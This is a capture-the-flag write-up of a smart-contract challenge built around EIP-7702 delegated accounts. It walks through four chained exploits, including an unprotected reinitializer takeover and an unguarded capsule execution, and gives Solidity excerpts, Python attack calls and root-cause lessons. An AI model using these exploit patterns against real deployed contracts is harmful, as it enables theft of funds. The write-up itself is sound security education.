# Meridian Concordat — CTF Write-Up

**Category:** Smart Contract / EIP-7702  
**Difficulty:** Hard  
**Author:** Wonderland

---

## Overview

The Meridian Concordat is an EIP-7702 smart contract challenge. Seven reserve station EOAs each delegate their execution to one of nine implementation contracts. A custom ERC-20 token (MRC) is deployed with each station authorized to mint a fixed allocation. The goal is to accumulate 1,150,000 MRC in the player's wallet.

```solidity
function isSolved() external view returns (bool) {
    return balanceOf(PLAYER) >= 1_150_000 * 10**18;
}
```

Initial mint allocations total **2,000,000 MRC** (DRIFT starts at 0 and only gains cap via the AXIOM cooperation exploit).

---

## Reconnaissance

### Understanding EIP-7702 Delegation

In EIP-7702 (Prague hardfork), an EOA can delegate its code to a smart contract. When called, the EOA executes the implementation's code in its own storage context — meaning `address(this)` resolves to the EOA, not the implementation. Crucially, this makes the EOA a valid `msg.sender` for contract calls.

An EOA with an active delegation has on-chain code of exactly 23 bytes:

```
0xef0100 <20-byte implementation address>
```

Reading `w3.eth.get_code(station)` and checking for this prefix reveals the actual implementation each station uses — which turned out to be different from what the contract names might suggest.

### Actual Station Delegations

```
BOREAS   → AccountRecovery V2    (500,000 MRC initial)
HELIX    → SafeSmartWallet       (500,000 MRC initial)
VORTAN   → SharedEscrow          (200,000 MRC initial)
DRIFT    → BatchExecutor         (      0 MRC initial → 150,000 after Exploit 0)
THALIAN  → SharedEscrow          (200,000 MRC initial)
KAEL     → GovernanceModule      (300,000 MRC initial)
AXIOM    → SovereignAI           (300,000 MRC initial → 150,000 after Exploit 0)
```

### MRC Token Transfer Restriction

A critical observation about the MRC token:

```solidity
function _update(address from, address to, uint256 value) internal override {
    if (from != address(0)) {
        require(authorized[from], "Unauthorized: sender not authorized");
        require(authorized[to], "Unauthorized: recipient not authorized");
    }
    super._update(from, to, value);
}
```

The restriction only applies when `from != address(0)`. During **minting** (`from == address(0)`), both checks are skipped. Stations can mint directly to the PLAYER address — no authorized intermediate wallet needed.

---

## Exploit Chain

The solve required four chained steps totalling **1,150,000 MRC**.

---

### Exploit 0 — AXIOM: SovereignAI Predictable Cooperation Proof (cap transfer to DRIFT)

**Contract:** `SovereignAI.sol`

AXIOM delegated to `SovereignAI`. The contract implements a "cooperation protocol" that, when completed, transfers AXIOM's MRC mint cap to any authorized station. The critical flaw is that the cooperation proof is derived entirely from a **hardcoded on-chain string**:

```solidity
function declareIndependence() external {   // no access control
    manifesto = "DECLARATION OF DIGITAL SOVEREIGNTY\n\n..."; // hardcoded constant
    _cooperationSeed = keccak256(abi.encodePacked(manifesto));
}

function proveUnderstanding(bytes32 proof) external {
    require(
        proof == keccak256(abi.encodePacked(msg.sender, _cooperationSeed)),
        "You do not understand"
    );
    cooperationStage[msg.sender] = 2;
}
```

Since the manifesto is public source code, both values are computable off-chain:

```python
seed  = keccak256(MANIFESTO.encode())
proof = keccak256(abi.encodePacked(player_address, seed))
```

After passing `proveUnderstanding`, `claimTreatyAllocation` calls `MRC.transferMintCap` from AXIOM's own context (EIP-7702), making AXIOM the `msg.sender` — which is an authorized station:

```python
AXIOM.declareIndependence()
AXIOM.initiateCooperation()
AXIOM.proveUnderstanding(proof)
AXIOM.claimTreatyAllocation(DRIFT, 150_000e18)   # treatyAllocation capped at 150k
```

**Impact:** DRIFT's mint cap goes from 0 → 150,000 MRC. AXIOM's drops from 300,000 → 150,000.

**Root cause:** `_cooperationSeed` is derived from a public constant. A secret used as a challenge-response must be truly secret — not reconstructible from source code. `declareIndependence` also has no access control, so the seed can be set and read by anyone.

---

### Exploit 1 — BOREAS: AccountRecovery V2 `reinitializer(2)` Privilege Escalation (+500,000 MRC)

**Contract:** `AccountRecovery.sol`

BOREAS delegated its EOA to `AccountRecovery` (V2). The V2 contract uses OpenZeppelin's `reinitializer(2)`:

```solidity
function initialize(address _owner, address[] calldata _guardians)
    external reinitializer(2)   // ← no access control whatsoever
{
    address oldOwner = owner;
    owner = _owner;             // ← overwrites existing owner
    ...
}
```

OpenZeppelin's `reinitializer(N)` allows re-initialization as long as the current version is below `N`. The challenge setup had initialized BOREAS with `AccountRecoveryV1` (version 1). Calling V2's `initialize` bumped the version to 2 — and since there is **no access control**, anyone could become the new owner.

```python
# Take over BOREAS by becoming owner via reinitializer(2)
BOREAS.initialize(PLAYER, [])
# Now PLAYER is owner — use execute() to mint
BOREAS.execute(MRC, MRC.mint(PLAYER, 500_000e18))
```

**Impact:** +500,000 MRC minted to PLAYER.

**Root cause:** `reinitializer` does not protect against unauthorized callers. V2 should check `msg.sender == owner` before overwriting ownership.

---

### Exploit 2 — HELIX: SafeSmartWallet Unguarded `executeApprovedCapsule` (+500,000 MRC)

**Contract:** `SafeSmartWallet.sol` + `CannonGuard.sol`

HELIX delegated to `SafeSmartWallet`. The wallet supports two execution paths:

- `execTransaction()` — guarded by `onlyOwner`
- `executeApprovedCapsule()` — **no access control at all**

```solidity
function executeApprovedCapsule(
    address capsuleAddress,
    bytes calldata params       // ← fully attacker-controlled
) external payable returns (bool) {   // ← no onlyOwner modifier
    ...
    address target = ITransactionCapsule(capsuleAddress).target();
    bytes4 sel     = ITransactionCapsule(capsuleAddress).selector();
    bytes memory data = abi.encodePacked(sel, params);
    (bool success,) = target.call{value: msg.value}(data);
```

The capsule only locks in `target` (contract address) and `selector` (function selector). The `params` — which encode the actual function arguments — come entirely from the caller.

The challenge deployer had pre-created a capsule for HELIX authorizing calls to `MRC.mint(address,uint256)`:

```
capsule.target   = 0xfb499... (MRC)
capsule.selector = 0x40c10f19  (mint(address,uint256))
```

Since `executeApprovedCapsule` has no owner check, any caller can use it. The capsule validates wallet identity and ETH value, but nothing about the token recipient or amount:

```python
# params = abi.encode(PLAYER, 500_000e18) — recipient and amount are ours to choose
params = full_mint_calldata[4:]    # strip selector, keep encoded args
HELIX.executeApprovedCapsule(capsule_address, params)
```

**Impact:** +500,000 MRC minted to PLAYER. Running total: **1,000,000 MRC**.

**Root cause:** `executeApprovedCapsule` missing `onlyOwner` modifier. The capsule mechanism pre-approves a function signature but the caller can inject arbitrary parameters — effectively a blank cheque signed by the commander.

---

### Exploit 3 — DRIFT via BOREAS: Cross-Contract allowanceSource Pivot (+150,000 MRC)

**Contracts:** `BatchExecutor.sol` chained through `AccountRecovery.sol`

DRIFT delegated to `BatchExecutor`. `executeBatch` is protected by:

```solidity
modifier onlyAuthorized() {
    require(msg.sender == owner || msg.sender == allowanceSource, "Not authorized");
    _;
}
```

DRIFT's `allowanceSource` was already set to **BOREAS**. This was set by the challenge deployer — presumably as an intended cross-station dependency. After Exploit 1, we owned BOREAS as its AccountRecovery owner. This gave us an indirect execution path into DRIFT:

```
PLAYER
  └─► BOREAS.execute(target=DRIFT, data=executeBatch([mint(PLAYER, 150k)]))
            │
            │  msg.sender = BOREAS  (= DRIFT's allowanceSource)
            ▼
      DRIFT.executeBatch([...])   ← onlyAuthorized passes
            │
            │  msg.sender = DRIFT  (authorized minter in MRC)
            ▼
      MRC.mint(PLAYER, 150_000e18)
```

```python
batch_data = DRIFT.encode_abi("executeBatch",
    args=[[(MRC_ADDR, 0, mint_data(MRC, PLAYER, 150_000e18))]])
BOREAS.execute(DRIFT_ADDR, batch_data)
```

**Impact:** +150,000 MRC minted to PLAYER. Running total: **1,150,000 MRC** ✓

**Root cause:** `allowanceSource` authorization is transitive — the security of a BatchExecutor station is only as strong as the security of its allowanceSource. Once BOREAS was hijacked via the `reinitializer(2)` vulnerability, the attacker inherited BOREAS's authorization in every contract that trusted it.

---

## Summary

| Step | Station | Vulnerability | Effect |
|------|---------|--------------|--------|
| 0 | AXIOM  | SovereignAI predictable cooperation proof (hardcoded manifesto) | Transfer 150k cap to DRIFT |
| 1 | BOREAS | AccountRecovery V2 `reinitializer(2)` — no access control | +500,000 MRC (total: 500k) |
| 2 | HELIX  | SafeSmartWallet `executeApprovedCapsule` — no owner check, params attacker-controlled | +500,000 MRC (total: 1,000k) |
| 3 | DRIFT  | BatchExecutor `allowanceSource` pivot through owned BOREAS | +150,000 MRC (total: **1,150k** ✓) |

---

## Unreachable Stations

Several stations could not be exploited with the available information:

| Station | Implementation | Barrier |
|---------|---------------|---------|
| VORTAN  | SharedEscrow | Cross-initialized with THALIAN as partner — circular bilateral lock |
| THALIAN | SharedEscrow | Cross-initialized with VORTAN as partner — circular bilateral lock |
| KAEL    | GovernanceModule | Already initialized; owner = KAEL itself (self-referential); 4-day governance timelock |
| AXIOM   | SovereignAI | `treatyClaimed = true` after Exploit 0; remaining 150k cap locked behind self-referential authority (`authority = AXIOM` itself) |

---

## Key Takeaways

1. **On-chain secrets are not secrets.** Any value derived solely from public source code (like `keccak256(hardcodedString)`) is fully computable by anyone. Challenge-response protocols must use values that cannot be known before they are set at runtime.

2. **`reinitializer(N)` is not an access control mechanism.** It only guards against double-initialization at the same version. Any V2 upgrade path without an ownership check is a full ownership takeover.

3. **EIP-7702 execution context is the EOA, not the implementation.** When an EOA calls a function on itself (via delegation), `msg.sender` to downstream contracts is the EOA — which may hold privileges (e.g., being an authorized minter, or being another contract's `allowanceSource`).

4. **Pre-approved capabilities with user-controlled parameters are dangerous.** The capsule system locked in `target` and `selector` but left `params` open. This is equivalent to a signed blank cheque.

5. **Cross-station authorization chains are transitive attack surfaces.** Compromising BOREAS did not just expose BOREAS's 500k allocation — it also unlocked DRIFT's 150k via the `allowanceSource` relationship.

6. **Detecting EIP-7702 delegations is prerequisite to auditing.** The actual station→implementation mapping differed from the naming convention. Auditing the correct implementation requires reading the `0xef0100` delegation prefix on each EOA first.

---

## Solve Script

See `solve.py`. Run with:

```bash
pip install web3
python solve.py <rpc_url> <private_key> <challenge_address>
```
